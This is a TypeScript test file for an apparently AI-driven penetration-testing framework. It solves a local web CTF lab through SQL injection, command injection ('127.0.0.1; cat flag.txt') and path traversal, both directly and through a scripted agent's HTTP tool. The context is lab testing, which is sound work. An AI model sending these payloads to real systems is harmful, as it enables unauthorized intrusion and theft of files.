import { type ChildProcess, spawn } from "node:child_process";
import { mkdtemp, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import type { TaskConfigFile } from "@attackgraph/shared";
import { RunContext } from "@openai/agents";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { AgentTaskExecutor } from "./agent-executor.js";
import { TaskHttpSession } from "./http-session.js";
import { TaskService } from "./task-service.js";

/**
 * WP8 acceptance: a real local Web CTF fixture is solved through the runtime
 * tools. The fixture is simulated for command execution but serves real HTTP.
 */

const LAB_SCRIPT = fileURLToPath(
  new URL("../../../fixtures/web-ctf-lab/server.mjs", import.meta.url),
);
const FLAG = "POCTF{l4b_acceptance}";

let lab: ChildProcess | undefined;
let labUrl: string;
let root: string;
let service: TaskService | undefined;

async function startLab(): Promise<string> {
  const child = spawn(process.execPath, [LAB_SCRIPT], {
    env: { ...process.env, CTF_PORT: "0", CTF_FLAG: FLAG },
    stdio: ["ignore", "pipe", "pipe"],
  });
  lab = child;
  return await new Promise<string>((resolve, reject) => {
    let output = "";
    const timer = setTimeout(() => reject(new Error("lab did not start")), 5000);
    child.stdout?.on("data", (chunk: Buffer) => {
      output += chunk.toString("utf8");
      const match = output.match(/listening on (http:\/\/[^\s]+)/);
      if (match?.[1] !== undefined) {
        clearTimeout(timer);
        resolve(match[1]);
      }
    });
    child.once("error", (error) => {
      clearTimeout(timer);
      reject(error);
    });
    child.once("exit", (code) => {
      clearTimeout(timer);
      reject(new Error(`lab exited early with ${code}`));
    });
  });
}

async function waitFor(check: () => boolean, timeoutMs = 3000): Promise<void> {
  const started = Date.now();
  while (!check()) {
    if (Date.now() - started > timeoutMs) throw new Error("condition not met in time");
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
}

type InvokableTool = {
  invoke: (context: RunContext, input: string) => Promise<unknown>;
};

async function invoke(
  agent: { tools: Array<{ name: string }> },
  name: string,
  input: unknown,
): Promise<string> {
  const entry = agent.tools.find((tool) => tool.name === name) as InvokableTool | undefined;
  if (entry === undefined) throw new Error(`missing tool: ${name}`);
  const result = await entry.invoke(new RunContext(), JSON.stringify(input));
  return typeof result === "string" ? result : JSON.stringify(result);
}

beforeEach(async () => {
  labUrl = await startLab();
  root = await mkdtemp(join(tmpdir(), "attackgraph-web-ctf-"));
});

afterEach(async () => {
  await service?.stop();
  service = undefined;
  lab?.kill("SIGTERM");
  lab = undefined;
  await rm(root, { recursive: true, force: true });
});

describe("Web CTF lab", () => {
  it("chains SQL injection, command injection, and path traversal", async () => {
    const http = new TaskHttpSession({ taskId: "lab", targets: [labUrl] });

    const robots = await http.request({ method: "GET", url: `${labUrl}/robots.txt` });
    expect(robots.body).toContain("/admin");
    expect(robots.body).toContain("/download");

    const login = await http.request({
      method: "POST",
      url: `${labUrl}/login`,
      headers: { "content-type": "application/x-www-form-urlencoded" },
      body: new URLSearchParams({ username: "admin' OR '1'='1' -- ", password: "x" }).toString(),
    });
    expect(login.status).toBe(200);
    expect(login.finalUrl).toBe(`${labUrl}/admin`);
    expect(login.body).toContain("管理后台");

    const ping = await http.request({
      method: "POST",
      url: `${labUrl}/admin/ping`,
      headers: { "content-type": "application/x-www-form-urlencoded" },
      body: new URLSearchParams({ host: "127.0.0.1; cat flag.txt" }).toString(),
    });
    expect(ping.body).toContain(FLAG);

    const download = await http.request({
      method: "GET",
      url: `${labUrl}/download?name=${encodeURIComponent("../flag.txt")}`,
    });
    expect(download.body).toContain(FLAG);
  });

  it("solves the lab through agent tools and persists artifacts", async () => {
    const executor = new AgentTaskExecutor({
      runnerFactory: (agent) => ({
        run: async () => {
          const login = JSON.parse(
            await invoke(agent, "http_request", {
              method: "POST",
              url: `${labUrl}/login`,
              headers: { "content-type": "application/x-www-form-urlencoded" },
              body: "username=admin%27+OR+%271%27%3D%271%27+--+&password=x",
            }),
          ) as { status: number; finalUrl: string; body: string };
          expect(login.finalUrl).toBe(`${labUrl}/admin`);

          const ping = JSON.parse(
            await invoke(agent, "http_request", {
              method: "POST",
              url: `${labUrl}/admin/ping`,
              headers: { "content-type": "application/x-www-form-urlencoded" },
              body: "host=127.0.0.1%3B+cat+flag.txt",
            }),
          ) as { body: string };
          expect(ping.body).toContain(FLAG);

          await invoke(agent, "capture_flag", {
            flag: FLAG,
            source: `${labUrl}/admin/ping`,
            evidence: ping.body,
          });
          return { output: "flag captured", turns: 1, usage: { inputTokens: 1, outputTokens: 1 } };
        },
      }),
    });
    service = new TaskService({ runsRoot: root, executor });
    await service.init();

    const config: TaskConfigFile = {
      version: 1,
      task: {
        name: "web-ctf-lab",
        targets: [labUrl],
        mode: "single",
        model: "fake/model",
        budget: { max_usd: 1, max_turns: 5 },
      },
    };
    const task = await service.createTask(config);

    await service.resumeTask(task.id);
    await waitFor(() => service?.getTask(task.id).status === "completed");

    const flags = JSON.parse(await readFile(join(task.runDir, "flags.json"), "utf8")) as {
      flags: Array<{ value: string; source: string }>;
    };
    expect(flags.flags).toEqual([
      expect.objectContaining({ value: FLAG, source: `${labUrl}/admin/ping` }),
    ]);

    const summary = await readFile(join(task.runDir, "task_summary.md"), "utf8");
    expect(summary).toContain("## 捕获 Flag");
    expect(summary).toContain(FLAG);

    const graph = await service.graph(task.id, "root");
    expect(graph.nodes).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ id: "FLAG", type: "milestone", title: `FLAG: ${FLAG}` }),
      ]),
    );
  });
});
